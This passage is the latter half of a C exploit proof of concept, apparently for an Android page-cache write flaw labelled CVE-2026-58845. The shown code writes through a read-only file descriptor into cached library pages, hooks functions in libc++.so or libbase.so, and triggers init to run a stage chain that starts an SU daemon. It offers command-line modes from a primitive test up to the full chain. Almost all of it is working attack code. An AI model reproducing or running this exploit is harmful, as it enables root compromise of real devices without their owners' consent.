        if (pid2 == 0) { sleep(1); _exit(0); }
        _exit(0);
    }
    int st;
    waitpid(pid, &st, 0);
}

static int exists(const char *p) { return access(p, F_OK) == 0; }

static int do_test(const char *path, int page)
{
    printf("vma_test/CVE-2026-58845 page-cache write test\n");
    if (is_erofs_path(path)) ensure_mm_keeper();
    int fd = open(path, O_RDONLY);
    if (fd < 0) { perror("open victim"); return 1; }
    struct stat st;
    fstat(fd, &st);
    printf("victim=%s mode=%04o size=%lld page=%d\n", path,
           (unsigned)(st.st_mode & 07777), (long long)st.st_size, page);
    if ((off_t)(page + 1) * 4096 > st.st_size) {
        fprintf(stderr, "victim too small for page %d\n", page);
        close(fd); return 1;
    }
    const char marker[] = "CVE58845-PAGECACHE-WRITE-OK";
    unsigned char before[64], after[64];
    off_t off = (off_t)page * 4096 + 0x100;
    pread(fd, before, sizeof(before), off);
    errno = 0;
    ssize_t wr = pwrite(fd, marker, sizeof(marker), off);
    printf("normal pwrite on O_RDONLY: ret=%zd errno=%d (%s)\n", wr, errno, strerror(errno));
    if (patch_file_pagecache(fd, off, marker, sizeof(marker), "test") != 0) {
        fprintf(stderr, "[-] primitive failed\n");
        close(fd); return 1;
    }
    pread(fd, after, sizeof(after), off);
    if (memcmp(after, marker, sizeof(marker)) == 0) {
        printf("page-cache write verified through read-only fd at 0x%llx\n",
               (unsigned long long)off);
        printf("    before: %.16s\n    after : %.16s\n", before, after);
        close(fd);
        return 0;
    }
    fprintf(stderr, "[-] verify mismatch\n");
    close(fd); return 1;
}

static int do_full(const char *img_path, const char *init_path)
{
    stage_logf("do_full enter img=%s init=%s", img_path, init_path);
    printf("CVE-2026-58845 full-chain PoC (init page-cache hook)\n");
    if (strlen(img_path) >= 192 || strlen(init_path) >= 192) {
        stage_logf("do_full image path too long");
        fprintf(stderr, "image path too long\n"); return 1;
    }
    if (!exists(img_path)) {
        stage_logf("do_full image not found");
        fprintf(stderr, "image not found: %s\n", img_path); return 1;
    }
    ensure_mm_keeper();

    char lib[1024];
    const char *libcxx = resolve_lib("libc++.so", lib, sizeof(lib));
    stage_logf("do_full libcxx=%s", libcxx ? libcxx : "(null)");
    int rc = -1;
    if (libcxx) {
        char save[1024]; snprintf(save, sizeof(save), "%s", libcxx);
        rc = patch_hook(save, "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_", init_path);
        stage_logf("do_full libcxx patch_hook rc=%d", rc);
    }
    if (rc != 0) {
        const char *libbase = resolve_lib("libbase.so", lib, sizeof(lib));
        stage_logf("do_full fallback libbase=%s", libbase ? libbase : "(null)");
        if (libbase)
            rc = patch_hook(libbase, "_ZN7android4base10LogMessageD1Ev", init_path);
        stage_logf("do_full libbase patch_hook rc=%d", rc);
    }
    if (rc != 0) {
        stage_logf("do_full could not patch any library");
        fprintf(stderr, "[-] could not patch libc++.so or libbase.so\n");
        return 1;
    }

    stage_logf("do_full trigger init hook");
    trigger_init_hook();
    stage_logf("do_full waiting for markers");
    static const char *markers[] = {
        "/dev/df", "/dev/df_i", "/dev/df_l", "/dev/df_m", "/dev/df_f", "/dev/df_x",
        "/dev/df_lc", "/dev/df_ln", "/dev/df_lo", "/dev/df_lfail",
        "/dev/dfm0", "/dev/dfm1", "/dev/dfm2", "/dev/dfm3",
        "/dev/dfm4", "/dev/dfm5", "/dev/dfm6", "/dev/dfme0", "/dev/dfme1",
        "/dev/dfme2", "/dev/dfmw0", "/dev/dfmw1"
    };
    static const char *marker_desc[] = {
        "init hook", "stage1 init", "stage1 loader", "stage1 module", "stage1 finish", "stage1 exit",
        "loader clone", "loader namespace", "loader open", "loader failure",
        "launching bootstrap", "loading prefs", "cloning zygote env", "setting partitions read-only",
        "disabling KSU modules", "starting SU daemon", "ksud late-load success",
        "loading prefs failed", "disabling KSU modules failed", "ksud late-load failed",
        "cloning zygote env warning", "setting partitions read-only warning"
    };
    int seen[sizeof(markers)/sizeof(markers[0])];
    memset(seen, 0, sizeof(seen));
    for (int t = 0; t < 500; t++) {
        usleep(10000);
        int all_done = 0;
        for (size_t i = 0; i < sizeof(markers)/sizeof(markers[0]); i++) {
            if (!seen[i] && exists(markers[i])) {
                seen[i] = 1;
                printf("marker: %s (%s)\n", marker_desc[i], markers[i]);
                if (!strcmp(markers[i], "/dev/dfm6") || !strcmp(markers[i], "/dev/dfme0") ||
                    !strcmp(markers[i], "/dev/dfme1") || !strcmp(markers[i], "/dev/dfme2"))
                    all_done = 1;
            }
        }
        if (all_done) break;
    }
    {
        static const char *epfx[] = { "lce", "gfe", "loe", "sfe" };
        char dp[64];
        for (size_t k = 0; k < sizeof(epfx)/sizeof(epfx[0]); k++) {
            for (int e = 1; e <= 130; e++) {
                snprintf(dp, sizeof(dp), "/dev/df_%s%d", epfx[k], e);
                if (exists(dp)) printf("diag marker %s\n", dp);
            }
        }
    }
    printf("loop markers: lc=%d ln=%d lo=%d lfail=%d\n",
           exists("/dev/df_lc"), exists("/dev/df_ln"),
           exists("/dev/df_lo"), exists("/dev/df_lfail"));
    printf("final markers: /dev/df=%d i=%d l=%d m=%d f=%d x=%d dfm0=%d dfm1=%d dfm6=%d\n",
           exists("/dev/df"), exists("/dev/df_i"), exists("/dev/df_l"), exists("/dev/df_m"),
           exists("/dev/df_f"), exists("/dev/df_x"), exists("/dev/dfm0"),
           exists("/dev/dfm1"), exists("/dev/dfm6"));
    stage_logf("do_full markers df=%d df_i=%d df_l=%d df_m=%d df_f=%d df_x=%d",
               exists("/dev/df"), exists("/dev/df_i"), exists("/dev/df_l"),
               exists("/dev/df_m"), exists("/dev/df_f"), exists("/dev/df_x"));
    return exists("/dev/df") ? 0 : 2;
}

static int do_probe(const char *lib, const char *sym)
{
    uint64_t hook = 0, cave = 0;
    uint32_t first = 0;
    stage_logf("probe enter lib=%s sym=%s", lib, sym);
    int rc = find_hook_target(lib, sym, &hook, &cave, &first, STAGE1_LEN);
    stage_logf("probe result rc=%d hook=0x%llx cave=0x%llx first=0x%08x",
               rc, (unsigned long long)hook, (unsigned long long)cave, first);
    if (rc == 0)
        printf("probe %s: hook=0x%llx cave=0x%llx first=0x%08x len=%u\n",
               lib, (unsigned long long)hook, (unsigned long long)cave, first, STAGE1_LEN);
    else
        printf("[-] probe failed for %s\n", lib);
    return rc;
}

static int do_erofstest(const char *path, uint64_t off, size_t len)
{
    if (is_erofs_path(path)) ensure_mm_keeper();
    stage_logf("erofstest enter path=%s off=0x%llx len=%zu",
               path, (unsigned long long)off, len);
    printf("erofstest: path=%s off=0x%llx len=%zu\n",
           path, (unsigned long long)off, len);
    int fd = open(path, O_RDONLY);
    if (fd < 0) {
        stage_logf("erofstest open failed errno=%d", errno);
        fprintf(stderr, "open failed: %s\n", strerror(errno));
        return 1;
    }
    if (off < 4096 || (off >> 12) == 0) {
        stage_logf("erofstest offset must be on page >= 1");
        close(fd); return 1;
    }
    unsigned char *buf = malloc(len);
    if (!buf || pread(fd, buf, len, (off_t)off) != (ssize_t)len) {
        stage_logf("erofstest pread failed errno=%d", errno);
        free(buf); close(fd); return 1;
    }
    stage_logf("erofstest pread ok; calling unchanged-byte write");
    int rc = patch_file_pagecache(fd, (off_t)off, buf, len, "erofs-unchanged");
    free(buf);
    if (rc != 0) {
        stage_logf("erofstest FAILED");
        close(fd); return 1;
    }
    unsigned char *chk = malloc(len);
    int ok = chk && pread(fd, chk, len, (off_t)off) == (ssize_t)len;
    free(chk);
    close(fd);
    stage_logf("erofstest %s", ok ? "OK" : "verify-read-failed");
    printf("[%s] erofstest unchanged write\n", ok ? "+" : "-");
    return ok ? 0 : 1;
}

static int do_patchtest(const char *lib, const char *img_path)
{
    if (is_erofs_path(lib)) ensure_mm_keeper();
    stage_logf("patchtest enter lib=%s img=%s", lib, img_path);
    printf("patchtest: patching a copy %s (no init trigger)\n", lib);
    int rc = patch_hook(lib, "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_", img_path);
    stage_logf("patchtest result rc=%d", rc);
    return rc == 0 ? 0 : 1;
}

static void usage(const char *a0)
{
    fprintf(stderr,
        "usage:\n"
        "  %s test <victim.so> [page]              safe page-cache write primitive test\n"
        "  %s probe <lib.so> [symbol]              find hook/cave only (no writes)\n"
        "  %s erofstest <file> <offset> [len]      unchanged-byte write via mprotect primitive\n"
        "  %s patchtest <libcopy.so> <img_path>    patch a libc++ copy in page cache, no trigger\n"
        "  %s <open_path> [init_visible_path]      full chain: patch libc++/base, trigger init hook\n"
        "     (e.g. /sdcard/payload.ext4 /data/media/0/payload.ext4)\n",
        a0, a0, a0, a0, a0);
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    stage_open();
    stage_logf("main enter argc=%d argv1=%s", argc, argc > 1 ? argv[1] : "(none)");
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = SIG_IGN;
    sigaction(SIGPIPE, &sa, NULL);

    g_linker_gadget = find_linker_svc();
    stage_logf("main linker gadget=0x%lx", g_linker_gadget);
    if (!g_linker_gadget) {
        fprintf(stderr, "[!] linker64 svc gadget not found\n");
        return 1;
    }
    printf("linker64 svc gadget = 0x%lx\n", g_linker_gadget);

    if (argc >= 3 && !strcmp(argv[1], "test")) {
        int page = argc >= 4 ? atoi(argv[3]) : 1;
        return do_test(argv[2], page);
    }
    if (argc >= 3 && !strcmp(argv[1], "probe")) {
        const char *sym = argc >= 4 ? argv[3] :
            "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_";
        return do_probe(argv[2], sym);
    }
    if (argc >= 4 && !strcmp(argv[1], "erofstest")) {
        uint64_t off = strtoull(argv[3], NULL, 0);
        size_t len = argc >= 5 ? (size_t)strtoull(argv[4], NULL, 0) : 532;
        return do_erofstest(argv[2], off, len);
    }
    if (argc >= 4 && !strcmp(argv[1], "patchtest")) {
        return do_patchtest(argv[2], argv[3]);
    }
    if (argc == 2) return do_full(argv[1], argv[1]);
    if (argc == 3) return do_full(argv[1], argv[2]);
    usage(argv[0]);
    return 64;
}
